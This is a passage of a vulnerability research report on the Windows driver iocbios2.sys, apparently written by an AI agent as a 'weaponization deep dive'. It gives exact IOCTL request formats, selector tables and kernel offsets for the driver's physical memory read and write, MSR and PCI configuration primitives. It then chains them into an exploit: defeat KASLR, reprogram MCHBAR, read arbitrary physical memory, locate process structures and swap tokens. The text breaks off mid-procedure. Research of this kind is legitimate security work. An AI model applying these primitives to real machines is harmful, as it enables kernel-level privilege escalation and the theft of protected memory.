# iocbios2.sys physical-read surface: 0x89FF2450, 0x244C, 0x2460, 0x2018/0x248C, 0x242C, 0x2444

Agent focus: `physical-read-primitive` (weaponization deep dive). All paths below are relative to the `ioc_vuln_poc` package unless noted. Target: `target/iocbios2.sys`, version string 6.5.4.1, SHA-256 `76a302042b11193b7692ee36071f5dc345b62c744e586970d6c3cdb9b1f1e666`.

---

## 1. Executive summary (top weaponization ideas)

1. **`0x89FF2450` is a genuine, non-destructive physical read primitive** (not just a PCI config helper). It does:
   `PA = ((uint64)PCI_cfg(0:0.0, 0x48) & 0x0000007FFFFF8000) + const[sel]`, then `MmMapIoSpace(PA, size, MmCached)` + `memcpy_s` to the caller's system buffer + unmap. `sel` is 0..11 and `size` is any 32-bit value up to the output buffer length and a practical MmMapIoSpace fast-path chunk limit (~64 KiB; see §3.1.1; no driver 0xC00 cap and no page-alignment requirement). With the host-bridge MCHBAR register (`0:0.0` offset `0x48`) at its normal high MMIO base, this reads the MCHBAR register window; **if MCHBAR can be reprogrammed**, the same IOCTL becomes a nearly full arbitrary physical read (all PAs `0x5918 <= PA < 0x8000000000`; 32KB-aligned base + fixed offsets + arbitrary length).
2. **`0x89FF2460` is the only unconditional non-destructive physical read without first rewriting MCHBAR**, but its starting PA is limited to 12 exact HPET addresses (`0xFED00000`, `0xFED00010`, `0xFED000F0` and the same trio at `0xFED01000`/`0xFED02000`/`0xFED03000`). `size` is a u32 (same `MmMapIoSpace` practical limit; 64KB safe; our live sweep succeeded through 16MB at HPET), so one call can read continuously upward from `0xFED00000` (HPET, LAPIC `0xFEE00000`, TPM, MCHBAR, and any RAM above 4 GB up to `0xFED00000 + 0xFFFFFFFF`). It cannot reach physical memory below `0xFED00000`.
3. **`0x89FF2018` with `0x89FF248C` is NOT a non-destructive physical read on RAM.** The driver maps the 32-bit cached PA (`0xC00` bytes, `MmNonCached`), copies `size` bytes from the request into the mapping, runs an OUT-byte DPC, then copies those same bytes back. On RAM it is a clobber-then-readback; it yields real data only when writes are ignored (BIOS ROM, option ROMs, read-only MMIO/config, potentially SMRAM). On RAM the first write destroys the original. The real assets of this path are the arbitrary 32-bit physical write (`0x201C`, safe `size <= 0xC00` per call), the ROM/MMIO read oracle, and the 32-bit physical address of the driver's contiguous allocation leaked by `0x89FF242C` (before `0x248C`).
4. **Complete physical/virtual read chain:** leak KASLR with `0x2444` (`MSR_LSTAR` = `nt!KiSystemCall64` at RVA `0x3aec80` for 19041.1; `MSR_CSTAR` = `0x3ae7c0`; both gave the same page-aligned kernel base in our runs), leak MCHBAR raw with `0x244C` sel 0, reprogram MCHBAR via `0x2488` byte-OUT to CF8/CFC where CONFIG_ADDRESS can be programmed (on real chipsets that accept sub-dword CF8 writes; on QEMU i440fx a dword CF8 write is needed, which the driver cannot do without PortHelper), or via ECAM discovery with `0x248C`+`0x2018` then `0x201C` ECAM write, then use `0x2450` as `phys_read()`. With physical read, scan for the `ntoskrnl` image or `SeSinglePrivilegeCheck` signature, find `_EPROCESS` via `ImageFileName`/`UniqueProcessId`, read `DirectoryTableBase` (`+0x28`), walk PML4/PDPT/PD/PT for arbitrary virtual reads (including other processes), and use `0x248C`+`0x201C` for targeted writes (gate patch, token swap, page-table edits).
5. **New/confirmed bug notes:** `0x2454` has a control-flow fallthrough so only selectors `{3,4,5,9,10,11}` actually write (selectors `{0,1,2,6,7,8}` return `0xC0000022` with no write). `0x2450`/`0x2454` ignore PCI config read failure: if `HalGetBusDataByOffset` leaves the system buffer untouched, the input qword becomes the "config value", giving an input-derived base (`(size & 0x7F) << 32` for `sel` 0..11). `0x244C` also ignores `HalGetBusDataByOffset` failure and reports success with an 8-byte buffer whose first 4 bytes are the input selector and whose tail is stale kernel pool bytes (dynamically observed on QEMU absent devices).

---

## 2. Dispatch and buffer model (needed to read every wire format correctly)

`IocDispatchDeviceControl` (`0x140001570`) handles all IOCTLs as **METHOD_BUFFERED** (`IoControlCode` in `Parameters.DeviceIoControl.IoControlCode`). The decompiler names:

- `MasterIrp` = `Irp->AssociatedIrp.SystemBuffer` (the shared input/output system buffer).
- `Options` = `Parameters.DeviceIoControl.InputBufferLength` (in the decompile it is read via the `Parameters.Create.Options` union alias).
- `Length` = `Parameters.DeviceIoControl.OutputBufferLength` (via `Parameters.Read.Length` union alias).
- `LowPart` = `Parameters.Read.ByteOffset.LowPart` = the IOCTL code.

Therefore: the I/O manager allocates one buffer of `max(InputBufferLength, OutputBufferLength)`, copies `InputBufferLength` input bytes into it, and after completion copies `min(IoStatus.Information, OutputBufferLength)` bytes back to the user output buffer. Bytes between `InputBufferLength` and that max (and tails beyond what the driver writes) are stale kernel pool/system-buffer contents and leak if the driver over-reports `Information`.

See `ioc_emu.py` `dispatch()` for the emulator equivalent. On QEMU/WinPE, the direct evidence for stale tails is `0x244C` sel 1..4 on absent devices: output was `01000000 00000000`, `02000000 00000000`, etc. (input selector echoed in the first dword, stale tail beyond).

---

## 3. Exact IOCTL wire formats and semantics

### 3.1 `0x89FF2450` — MCHBAR-based physical read (primary)

Requirements and checks (in order):

1. `InputBufferLength >= 8`; else `STATUS_BUFFER_TOO_SMALL (0xC0000023)`, `Information=0`.
2. Read input qword at offset 0 as `{ u32 selector; u32 size; }`.
3. `OutputBufferLength >= size`; else `0xC0000023`, `Information=0`.
4. Privilege gate (`SeAuditPrivilege` OR `SeSystemEnvironmentPrivilege`); failure -> `0xC0000061 (STATUS_PRIVILEGE_NOT_HELD)`, `Information=0`.
5. Read 8-byte PCI config qword at **bus 0, device 0, function 0, offset 0x48** via `HalGetBusDataByOffset(PCIConfiguration, BusNumber=0, SlotNumber=0, Buffer=SystemBuffer, Offset=0x48, Length=8)`.
6. `v81 = config_qword`; `base = config_qword & 0x0000007FFFFF8000` (bits 15..38 preserved, bits 0..14 cleared, bits 39..63 dropped).
7. Select `const` by `selector`:

| selector | MCHBAR offset | selector | MCHBAR offset |
|---:|---:|---:|---:|
| 0 | `0x5948` | 6 | `0x5998` |
| 1 | `0x5E04` | 7 | `0x59C2` |
| 2 | `0x5918` | 8 | `0x5E08` |
| 3 | `0x5990` | 9 | `0x5994` |
| 4 | `0x59A4` | 10 | `0x5DA4` |
| 5 | `0x59A0` | 11 | `0x5DA0` |

Selector > 11 -> `0xC0000022 (STATUS_ACCESS_DENIED)`, `Information=0`.

8. `PA = base + const`; call `IocReadPhysicalRange({PA, size})` -> `IocReadMappedPhysical(SystemBuffer, size, PA)`:
   - `size == 0` -> `0xC0000002`; `IocReadPhysicalRange` converts any negative status to `0xC0000001` and `BytesRead=0`.
   - `MmMapIoSpace(PA, size, MmCached)`; NULL -> `0xC0000003` -> returned as `0xC0000001`.
   - `memcpy_s(SystemBuffer, size, mapped_va, size)` inside `__try` (the `__except` filter compares exception code to `1`, so a real fault is not caught as intended; see exception-filter findings).
   - `MmUnmapIoSpace(mapped_va, size)`.
   - On success `IocReadPhysicalRange` sets `*BytesRead = size`; dispatch sets `Irp->IoStatus.Status = 0`, `Information = size`, so the user gets `min(size, OutputBufferLength)` bytes (with the check above, all `size` bytes).

Key facts:

- **Address width:** `base` is 39-bit (`0x7FFFFF8000` mask); with `const < 0x8000`, maximum mapped start PA is `0x7FFFFFDE08` (< 512 GB). Bits 39..63 of the config register are ignored. Because `size` is independent u32, a mapping started below 512 GB can extend up to ~4 GB beyond that start.
- **No driver-enforced 0xC00 cap; real limit is MmMapIoSpace system-PTE allocation:** `size` is u32. `MmMapIoSpaceEx` (ntoskrnl 19041.1 RVA 0x2E8D68, disassembled by architecture-chains and verified here) maps `nPages = ceil(((PA & 0xFFF) + size + 0xFFF) / 0x1000)` pages, returns `VA = page_base + (PA & 0xFFF)` (so **no page-alignment requirement** on PA). It then reserves `nPages` system PTEs via `0x14027B644`; that helper has a fast path for `nPages <= 0x40` (64 pages = 256 KiB) and a slower contiguous-PTE bitmap search for `0x41..0x1FF` and another path for `>=0x200` which can fail under WinPE fragmentation (pci-dma observed a 1 MiB read at PA 0x10005918 fail with 0xC0000001; not a 4 KiB cap, and not an alignment fault). Our live 64 KiB read at PA 0x5948 used 17 pages (fast path) and succeeded. Practical rule: use chunks <=64 KiB (and ideally <=0x3F600 for unaligned base) — with programmable base, any PA>=0x5918 needs at most `0x7FFF + len` (~36 KiB for 4 KiB read) from selector 2, so it stays in the fast path and per-selector offsets are not a reachable-residue limit.
- **Read-only/no write:** `IocReadMappedPhysical` only `memcpy_s` from mapped VA to SystemBuffer; it never writes physical memory.
- **Cache attribute:** `MmCached` for `0x2450` (contrast `0x2018` cached path which uses `MmNonCached`).
- **Config read failure:** `IocReadPciConfig8` ignores `HalGetBusDataByOffset`'s return and always returns 0 unless an exception fires. If HAL fails without writing the buffer, the system buffer still contains the input qword `(size<<32)|selector`. Then `base = ((size<<32)|selector) & 0x7FFFFF8000`. For `selector` 0..11 (only bits 0..3 set), this is `(size & 0x7F) << 32`; the selector's high bits are 0 and bits 15..31 of base stay zero. So a config read failure yields a semi-attacker-controlled base at 128 GB granularity, not full arbitrary. (Emulator proof section 1b.)
- On QEMU i440fx, `0x244C` sel 0 returned `0`, i.e. MCHBAR read as zero; consequently all 12 `0x2450` selectors read physical `0x5948..0x5E08` and matched the PhysHelper oracle byte-for-byte (proven).

**Request bytes:** `struct.pack('<II', selector, size)`; for reading 32 bytes at PA `0x12DE4B30` with selector 2 (`0x5918`): base `0x12DD8000`, offset `0x7218`, size `0x7238`, input `02 00 00 00 38 72 00 00`, output length `0x7238`; bytes `0..0x7237` back, target at offset `0x7218`.

**Emulator evidence (mask/truncation):**

```text
REQ cfg48=0xffffffffffffffff in=0000000001000000 -> mapped=0x7fffffd948 expected=0x7fffffd948
REQ cfg48=0x00000000fed10001 in=0000000001000000 -> mapped=0xfed15948 expected=0xfed15948
REQ cfg48=0x123456789abcdef0 in=0000000001000000 -> mapped=0x789abcd948 expected=0x789abcd948
```

**Dynamic evidence (WinPE 19041.1, QEMU i440fx):** all 12 selectors matched PhysHelper at `0x5948,0x5E04,0x5918,0x5990,0x59A4,0x59A0,0x5998,0x59C2,0x5E08,0x5994,0x5DA4,0x5DA0` (16-byte read each). Large 64KB read proof is in the second run (`PRTEST2.TXT`, see section 7).

### 3.1.1 Reconciliation: maximum length and alignment of `0x2450`/`0x2454`

- **No page-alignment requirement.** `MmMapIoSpaceEx` takes `PA & 0xFFF` and maps `ceil((offset+len)/0x1000)` pages starting at `PA>>12`, then returns VA + offset. Our live `0x2450` 64 KiB read at unaligned PA `0x5948` matched PhysHelper 65,536/65,536 bytes; prtest3 also read windows at unaligned start `base+0x5918/0x5948` and returned bytes at the expected offset. pci-dma's 1 MiB failure at PA `0x10005918` was **not** an alignment failure.
- **Why 1 MiB failed while 64 KiB succeeded.** `MiReserveSystemPtes` fast path at `0x14027B6A2` accepts `pages <= 0x40` (64 pages = 256 KiB); larger requests use a slow contiguous-PTE bitmap search (`0x41..0x1FF` pages) or other path, which can fail in a fragmented WinPE system-PTE pool. 64 KiB at unaligned `0x5948` needs 17 pages (`0x11`); 1 MiB at `0x10005918` needs 258 pages (`0x102`, slow path) and returned `STATUS 0xC0000001` in pci-dma's q35 run. So the driver has **no hard 0x1000/0xC00 cap**; the practical safe limit is **<=64 KiB per call** (for an unaligned PA, exact fast-path max is `0x40000 - (PA & 0xFFF)` bytes: e.g. selector 2 `offset=0x918` -> 0x3F6E8; selector 0 `offset=0x948` -> 0x3F6B8). Larger chunks may work if system PTEs are contiguous; test the target OS.
- **Per-selector offsets are not a 16% reachable-residue limit.** With MCHBAR rewritten, each call can choose a 32 KiB-aligned base. For any target `PA >= 0x5918`, use selector 2 (`0x5918`) and set `base = (PA - 0x5918) & ~0x7FFF`; the target offset is in `[0, 0x7FFF]`, so one call with `size = offset + len` (<= ~36 KiB for a 4 KiB read) covers it inside the 64-page fast path. The union over bases is all PAs `>= 0x5918`; the 12 selector offsets only matter when the base is fixed (e.g., unmodified MCHBAR) or when avoiding extra calls. `0x2454` uses the same `MmMapIoSpace` path and the same practical length limit.

### 3.2 `0x89FF2454` — same base/offsets, physical write (with selector fallthrough bug)

- Input: `{ u32 selector; u32 size; u8 data[size]; }`; minimum input length is `v21 = (size <= 1 ? 9 : size + 8)`; `OutputBufferLength >= 4`; gate required.
- Address formula identical to `0x2450`: `PA = (PCI_cfg(0:0.0,0x48) & 0x7FFFFF8000) + const[selector]`, 12 selectors same table.
- Pool header + 0xC + size bytes; `IocWritePhysicalRange` does `IocWriteMappedPhysical(Source, size, PA)` = `MmMapIoSpace(PA,size,MmCached)` + `memcpy_s(mapped,size,data,size)` + unmap. Output 4 bytes = internal status (0 on success), `Information=4` on success, 0 on failure.
- **Verified fallthrough bug** (disassembly `0x140001ce4..0x140001dc2`): selector chain:
  - `0,1,2,6,7,8` load their constant and jump to `0x140001db1`: `mov [rbx],rax` then **fall straight into `0x140001db4`** which sets status `0xC0000022`, `Information=0`, and frees the pools, without calling `IocWritePhysicalRange`.
  - `3,4,5,9,10,11` jump to `0x140001d70` which builds the header/data, adds `base`, calls `IocWritePhysicalRange`, and only then frees.
  - So only selectors `{3,4,5,9,10,11}` perform a write. (Confirmed independently by verifier agent; our disassembly agrees.)
- When config read fails, same input-qword-as-base issue as `0x2450`.

### 3.3 `0x89FF244C` / `0x89FF2458` — fixed PCI config slots, bus from MSR 0x300 byte 1

`IocReadPciConfig8` / `IocWritePciConfig8` take a 4-byte PCI address `[bus, device, function, offset]`: bus = byte0, slot = `(byte1 & 0x1F) | (0x20 * (byte2 & 7))` (WDK `PCI_SLOT_NUMBER`: DeviceNumber low 5 bits, FunctionNumber bits 5..7; we verified on Microsoft Learn that `HalGetBusDataByOffset` takes a packed `PCI_SLOT_NUMBER`), offset = byte3; length fixed 8 bytes.

`0x89FF244C` (`InputBufferLength>=4`, `OutputBufferLength>=8`, gate):
- sel 0 -> bus 0, DeviceNumber 0, Function 0, offset `0x48` (MCHBAR register).
- sel 1 -> bus = **byte 1 of MSR 0x300** (read via `RDMSR 0x300` at `IocReadMsr300Byte1`), DeviceNumber `0x0A` (`0x0A`), Function 0, offset `0xD8`.
- sel 2 -> same bus, Device `0x0A`/Fn 0, offset `0xE8`.
- sel 3 -> same bus, Device `0x1E`/Fn 0, offset `0xD8`.
- sel 4 -> same bus, Device `0x1E`/Fn 0, offset `0xE8`.
- sel >4 -> `0xC0000022`, info 0. If `RDMSR 0x300` fails, sel 1..4 -> `0xC0000022`.
- Always returns `Irp.Status=0`, `Information=8` for sel 0..4; `IocReadPciConfig8` ignores HAL's returned byte count and only maps exception code 1 to `0x80010001`.

`0x89FF2458` (`InputBufferLength>=0xC`, `OutputBufferLength>=4`, gate):
- Input: `{ u32 selector; u8 data[8]; }` (8-byte value at offset 4); only selectors 1..4 valid (sel 0 and >4 -> `0xC0000022`, info 0; no way to rewrite host-bridge `0:0.0 0x48` via `0x2458`).
- Calls `HalSetBusDataByOffset(PCIConfiguration, bus=MSR0x300.byte1, slot=0x0A/0x1E, Buffer=data, Offset=0xD8/0xE8, Length=8)`; ignores HAL return; outputs 4-byte status 0 on success (or exception 0x80010001 internally; `Status` written into `MasterIrp` at offset 0), `Information=4`.
- Dynamic proof on QEMU: user output for sel 1..4 was `00 00 00 00`; emulator logged exact HAL calls `(bus=0xAB, slot=10, off=0xD8/0xE8)`, `(bus=0xAB, slot=30, ...)` after setting MSR 0x300=0xAB00, and sel 0 returned `0xC0000022`.
- On QEMU WinPE, MSR 0x300 read returned 0, so bus=0; devices 0x0A/0x1E absent. Dynamic `0x244C` sel 1..4 output `0100000000000000`, `0200000000000000`, `0300000000000000`, `0400000000000000`: HAL left the system buffer untouched, so the first dword is still the input selector and bytes 4..7 are stale system-buffer bytes (4-byte kernel pool leak). This is real proof of the failure/leak behavior. `sel 5` returned Win32 error 5 (STATUS_ACCESS_DENIED 0xC0000022).

### 3.4 `0x89FF2460` — true physical read from fixed HPET addresses, large u32 size (same MmMapIoSpace limits)

- Checks: `InputBufferLength >= 8`; `OutputBufferLength >= 8` (only! not `>= size`); gate.
- Input: `{ u32 selector; u32 size; }`. `selector` must exactly match one of the 12 dwords at RVA `0x4268` (we dumped from `.rdata`):

```text
0xFED00000 0xFED00010 0xFED000F0
0xFED01000 0xFED01010 0xFED010F0
0xFED02000 0xFED02010 0xFED020F0
0xFED03000 0xFED03010 0xFED030F0
```

Any other value (e.g. `0xFED00004`) -> `0xC0000022`, info 0.
- Calls the same `IocReadPhysicalRange({PA=selector, size})`, i.e. `MmMapIoSpace(MmCached)` + `memcpy_s` + unmap; no physical write. `Information=size` on success (so user copy is `min(size, OutputBufferLength)`); on failure `0xC0000001`, info 0.
- Because `size` is u32 and not checked against `OutputBufferLength`, a large `size` **overflows the system buffer allocation** if `OutputBufferLength` is only 8 (existing `0x2460` pool overflow/BSOD finding); always supply `OutputBufferLength >= size` for a clean read. It calls the same `MmMapIoSpaceEx`; prtest4 live sweep at `0xFED00000` succeeded for sizes 0x1000..0x1000000 (16MB), while 0x2450 at low PA 0x5948 succeeded through 0x180000 and failed at >=0x200000 in our run; use <=64KB for reliability.
- Reachable range: exactly `[selector, selector + size)`. With selector `0xFED00000` and `size` up to `0xFFFFFFFF`, one call covers `0xFED00000..0x1FECFFFFF` (about 8 GB above HPET). That includes HPET, LAPIC `0xFEE00000`, TPM, MCHBAR (typical `0xFED10000`), and physical RAM above 4 GB if present; it cannot reach below `0xFED00000` (low RAM, BIOS ROM, ECAM usually below). Starting at `0xFED01000` etc moves the start upward. The 12 entries make it impossible to start below `0xFED00000`.

### 3.5 `0x89FF2018`, `0x89FF201C`, `0x89FF248C`, `0x89FF242C` — cached physical write/readback and PA leaks

`0x89FF248C` (`InputBufferLength>=4`, gate; OutputBufferLength not checked):
- Input `{ u32 physical_address; }`; writes `DeviceExtension+0x1B8 = 1` and `DeviceExtension+0x1BC = physical_address` (32-bit). `Irp.Status=0`, `Information=4`; system buffer unchanged, so with OutLen>=4 the output echoes the input PA.

`0x89FF2018` (`InputBufferLength>=7`, `OutputBufferLength >= size`, gate):
- Input: byte 0..3 = `size`, byte 4 = `port` (8-bit; zero-extended to 16-bit port), byte 5 = `value`, bytes 6..6+size-1 = `payload` (the driver does not verify InputBufferLength >= size+6; source is SystemBuffer+6, so if size > InLen-6 it reads system-buffer tail).
- Allocates a `0x78` pool (tag `0x52494D53` 'SMIR'); then:
  - If `Unknown1B8[0] != 0` (i.e. `0x248C` was called): `v11 = MmMapIoSpace(cached_PA, 0xC00, MmNonCached)`.
  - Else: `v11 = MmAllocateContiguousMemory(size, HighestAcceptableAddress=0xFFFFFFFF)`.
- `memcpy_s(v11, size, SystemBuffer+6, size)` (writes payload to physical target).
- Sets up DPC context: port = byte4, value = byte5, TransferContext at v11's physical address? It stores `*PoolWithTag = MmGetPhysicalAddress(v11)`; DPC `IocWritePortForPhysicalReadDpc` calls `IocWriteIoPortByte(EchoFirst=0, EchoSecond=low32 phys, Port, Value)` -> `__outbyte(Port, Value)` on the BSP. Then stores `PoolWithTag[1].HighPart = low32 phys` and `PoolWithTag[2].LowPart = 0` (EchoFirst). Extension+0x188 = low32 phys; Extension+0x18C = 0.
- If DPC status != 0x80010001: `memcpy_s(SystemBuffer, size, v11, size)` (reads back from v11).
- Unmaps `MmUnmapIoSpace(v11, 0xC00)` if cached, else `MmFreeContiguousMemory(v11)`.
- `Irp.Status=0`, `Information = size` (or 0 if the OUT exception path sets DPC status 0x80010001). Post-call, `0x2018` also copies Extension+0x188/0x18C into dead-ish cache at +0x190/0x194 and sets word +0x198=1 on first success if `(low32 phys & 0x8000)==0` (not read by any IOCTL in this driver).
- **Consequence:** cached mode writes then reads back. Dynamic proof: with cached PA `0x000F0000` (BIOS ROM) and payload of `0x40` `0xAA` bytes, output matched PhysHelper ROM content exactly; on RAM at the `0x242C`-leaked PA, output was the payload (`0x00` x 0x40) and PhysHelper post-read confirmed the RAM had been zeroed. Before `0x248C` (non-cached), it only reads back its own contiguous allocation.
- Mapping size is always `0xC00` in cached mode; if `size > 0xC00`, `memcpy_s` overflows the mapping (and the readback reads past it). Keep `size <= 0xC00` per call or use multiple cached addresses.

`0x89FF201C` (`InputBufferLength >= size + 7`, `OutputBufferLength >= 4`, gate):
- Input: same `{u32 size; u8 port; u8 value; u8 payload[size]; u8 pad}` with one extra pad byte required (`size+7`). Note the stricter InLen check is `size+7`, one more than `0x2018`.
- Same mapping choice (cached 0xC00 or contiguous); copies payload to `v11`; DPC `IocWritePortForPhysicalWriteDpc` with `EchoFirst=1` -> same `__outbyte(port,value)`; no readback; Extension+0x188=low32 phys, +0x18C=1. On success `Irp.Status=0`, `Information=4`; output 4 bytes = internal status (`0`, or `0xC0000017` if allocation/mapping failed). This is the arbitrary 32-bit physical write primitive (`size <= 0xC00` safe).
- **Side effect:** both `0x2018` and `0x201C` also OUT one byte to port `byte4` with value `byte5` (port is only 8-bit). For `0x201C` this is the write DPC; choose harmless port/value (e.g. 0x80/0x00) when you only want memory access. (`0x2484`/`0x2488` are the 16-bit port OUT IOCTLs.)

`0x89FF242C` (`OutputBufferLength >= 8`, gate):
- Output 8 bytes: `dword0 = Extension+0x188` = low 32 bits of the physical address of the most recent `0x2018`/`0x201C` mapped/allocated buffer; `dword1 = Extension+0x18C` = 0 after `0x2018`, 1 after `0x201C` (and set to command echo/0 by `0x2484`, leaving 0x188 unchanged if that path was last). `Status=0`, `Information=8`, no input needed.
- Before `0x248C`, `0x2018` uses `MmAllocateContiguousMemory(size, 0xFFFFFFFF)` so its PA is guaranteed `< 4GB`; `0x242C` leaks that full low-32-bit PA after the buffer has already been freed. Dynamically observed `0x7ff84000` (then a helper pre-read of that address still saw our payload). After `0x248C`, `MmGetPhysicalAddress(mapped_va)` returns the cached PA (low32), so `0x242C` just echoes it plus flag 0/1.

### 3.6 `0x89FF2444` — arbitrary MSR read (KASLR + per-CPU leaks)

- Checks: `InputBufferLength >= 0x18`, `OutputBufferLength >= 0x818`, gate. No MSR allow-list enforcement in the actual DPC (it loops over input indices; allow-list check is nominally used only to pick a failure label but status is overwritten to 0 afterwards).
- Input 24 bytes: `{ u64 ProcessorMask; u32 MsrIndex[4]; }` (indices at offsets 8, 0xC, 0x10, 0x14). Example input for CPU0 LSTAR/STAR/CSTAR/TSC: `mask=1`, indices `[0xC0000082, 0xC0000081, 0xC0000083, 0x10]`.
- Output 0x818 bytes: `u64 InterruptTimeMs @0x00`, `u64 Tsc @0x08`, `u64 CompletedMask @0x10`, then 4 slots × 64 CPUs × u64: slot `s`, CPU `c` value at offset `0x18 + 8*(c + 64*s)`. `IocCollectTimedProcessorSample` zeroes the output first, so an invalid/faulting MSR leaves 0 (no stale leak here).
- Dynamic WinPE values (QEMU i440fx):
  - safe run: `LSTAR = 0xfffff802719c1c80`, `STAR = 0x0023001000000000`.
  - our prtest run: `LSTAR = 0xfffff804407bbc80`, `STAR = 0x0023001000000000`, `CSTAR = 0xfffff804407bb7c0`.
- KASLR formula for 19041.1: `nt_base_va = LSTAR - 0x3aec80` (KiSystemCall64; pushes user CS `0x33` at `0x1403aeca1`) and also `CSTAR - 0x3ae7c0` (KiSystemCall64/32 compat stub; pushes `0x23`). Both produced the same page-aligned base in both runs (safe: `0xfffff80271613000`; QEMU: `0xfffff8044040d000`). Note that base alignment observed was 4KB-page aligned, not assumption of 2MB. To confirm at runtime, check both candidate RVAs and/or verify the later physical signature scan.
- Other useful MSR indices for the full chain: `0xC0000082` LSTAR, `0xC0000081` STAR, `0xC0000083` CSTAR, `0xC0000102` KERNEL_GS_BASE (per-CPU kernel GS base / KPCR pointer), `0xC0000101` GS_BASE, `0x174`/`0x175` SYSENTER_CS/EIP, `0x1B` APIC_BASE, plus MSR 0x300 (bus number). 0x2444 can read any of these regardless of allow-list.

### 3.7 Reachability matrix (which regions can each primitive read?)

`MCHBAR` is the 64-bit value at PCI `0:0.0` offset `0x48`; `B = MCHBAR & 0x7FFFFF8000`; `C[s]` is the selector constant. Typical Intel client MCHBAR is high MMIO (e.g. around `0xFED10000`); QEMU i440fx reports 0 (verified). `PA` values assume standard x86-64 4-level paging/PCI hole layout; exact holes depend on platform.

| Primitive | True read? | Address range | Writes first? | Max per call | Notes / reachable regions |
|---|---|---|---|---|---|
| `0x2450` (default, no MCHBAR change) | yes | `B + C[sel]` + `[0,size)` (sel 0..11) | no | u32 (limited by OutLen/MmMapIoSpace) | Reads MCHBAR MMIO registers; with large size reads contiguous upward from ~MCHBAR base. Cannot choose arbitrary base. |
| `0x2450` after MCHBAR rewrite | yes | any start `PA >= 0x5918` and `< 0x8000000000` (via base+offset; length may extend beyond 512GB) | no | u32 | Covers low RAM, page tables, EPROCESS, BIOS ROM (>=0x5918), ECAM, MMIO, SMRAM/TSEG, high RAM. Min unreadable: `0x0..0x5917`. |
| `0x2460` (HPET) | yes | `[selector, selector+size)`, selector in 12 HPET addrs `0xFED00000..0xFED030F0` | no | u32 | Reaches HPET/LAPIC/TPM/MCHBAR and RAM/MMIO above HPET, up to `0xFED030F0+0xFFFFFFFF`; does NOT reach below `0xFED00000`. |
| `0x2018` + `0x248C` cached | only if writes ignored | 32-bit PA `0..0xFFFFFFFF`, maps `0xC00` | **yes** (payload from SystemBuffer+6) | `<=0xC00` safe | True read for ROM/option ROM/RO MMIO/config; RAM is clobbered first then returned as payload. |
| `0x2018` without `0x248C` | no (scratch) | driver contiguous buffer `<4GB` | yes (same buffer) | size | Not a target read; `0x242C` leaks buffer PA. |
| `0x201C` + `0x248C` | write only | 32-bit PA | yes | `<=0xC00` safe | Arbitrary physical write; after write, readback requires `0x2018` (which rewrites again). |
| `0x244C` | PCI config only | 5 fixed cfg slots | no | 8 bytes | Leaks raw MCHBAR (sel0) and 4 fixed config qwords; stale 4 bytes on failure. |
| `0x2444` | MSR only | 4 MSRs per call, any index | no | 8 bytes ×4×CPUs | KASLR/KPCR leaks. |

Physical regions specifically:
- **RAM (low, <4GB):** only via `0x2450` with MCHBAR rewritten (or if unaffected MCHBAR happens to be low); `0x2018` on RAM destroys data; `0x2460` cannot reach below `0xFED00000`.
- **RAM above 4GB:** reachable via `0x2460` if system places RAM in `[0xFED00000, 0x1FECFFFFF]` (typically 4GB..~8GB) and via `0x2450` (default large size from MCHBAR, or arbitrary with rewrite).
- **MMIO (HPET/LAPIC/TPM/etc.):** `0x2460` and `0x2450` (default from MCHBAR upward) both read.
- **PCI ECAM:** if ECAM lies above MCHBAR or HPET, `0x2450`/`0x2460` can read it; with MCHBAR rewrite `0x2450` reads any ECAM. ECAM itself is typically below MCHBAR (e.g. `0xE0000000` vs `0xFED10000`), so default `0x2450` likely cannot reach it. `0x2018` cached can probe/read read-only ECAM dwords below 4GB.
- **BIOS ROM:** `0x2018` cached can read ROM (writes ignored) at 0xF0000-0xFFFFF and ROM BARs; `0x2450` after MCHBAR rewrite can read all ROM (any PA >=0x5918); default `0x2450` can only if MCHBAR base below 0xF0000 (unlikely) or large size from HPET public? no.
- **SMRAM/TSEG:** with MCHBAR rewrite `0x2450` can read any SMRAM/TSEG physical address if chipset allows host reads; `0x2018` cached may read legacy SMRAM if chipset ignores writes (depends on SMRAM D_OPEN/G_SMRAME state); `0x2460` can read if above HPET; QEMU proof pending for actual SMRAM behavior.
- **Page tables / `_EPROCESS`:** require arbitrary physical read; `0x2450` + MCHBAR rewrite is the practical route.

---

## 4. Complete arbitrary physical/virtual read chain

### 4.1 Stage 0 — open and gate

- Open `\\.\iocbios2`; any user can open because `FILE_ANY_ACCESS` and default DACL, but all sensitive IOCTLs require `SeAuditPrivilege` OR `SeSystemEnvironmentPrivilege` via `SeSinglePrivilegeCheck`. Enable whichever is held (`set_priv(SE_AUDIT_NAME/SE_SYSTEM_ENVIRONMENT_NAME,1)`; existing report proves low-priv token with only SeAudit works).
- `0x89FF2004` returns `0x06050104` (6.5.1.4 numeric) unprivileged; not needed.

### 4.2 Stage 1 — leaks

1. `0x2444`: send `mask=1`, `[0xC0000082,0xC0000081,0xC0000083,0xC0000102]`, OutLen=0x818. Read `LSTAR`, `STAR`, `CSTAR`, `KERNEL_GS_BASE`; compute `nt_base_va = LSTAR - 0x3aec80` (and verify `CSTAR - 0x3ae7c0 == nt_base_va`; if KPTI off and LSTAR points to non-shadow variant, also check `LSTAR - 0x3ae7c0`, but both stubs observed in 19041.1/QEMU). This defeats KASLR and gives `nt!SeSinglePrivilegeCheck = base + 0x5e4b30`, `PsInitialSystemProcess = base + 0xcfb420`, etc. (Export RVAs from `reference/ntoskrnl_10.0.19041.1_x64.exe`.)
2. `0x244C` sel 0: 4-byte input `00000000`, out 8 bytes = raw MCHBAR qword. Compute `B = qword & 0x7FFFFF8000`. This is the default base of `0x2450`; also reveals whether MCHBAR is enabled/low/high (plus low bit / alignment).
3. Optional `0x244C` sel 1..4 to read devices `0:0x0A`/`0:0x1E` cfg `0xD8`/`0xE8`; set `MSR 0x300` via `0x2424`/`0x2440` (allowed) to choose bus `0..255` (`byte1` of MSR 0x300) first. Also useful: `0x242C` after a non-cached `0x2018` leaks the low32 PA of the driver's contiguous buffer (`<4GB`), proving/calibrating physical RAM existence/layout.
4. `0x2460` with selector `0xFED00000`, `OutLen=size`: read HPET/LAPIC/TPM/high-MMIO (and high RAM if present) non-destructively with no prerequisites.

### 4.3 Stage 2 — make `0x2450` arbitrary: reprogram MCHBAR

`0x2450` takes its base from `PCI 0:0.0 cfg 0x48` each call. Two routes to write it:

**Route A (direct, 32-bit only, chipset-dependent): `0x2488` byte-OUT to CF8/CFC.**
`0x2488` writes one byte to a 16-bit I/O port: input 0x17 bytes, `port = u16@4`, `value = byte@6`; output 4 bytes echoes the command dword (`Request+6`). To write a dword of PCI config at `0:0.0` offset `0x48`:
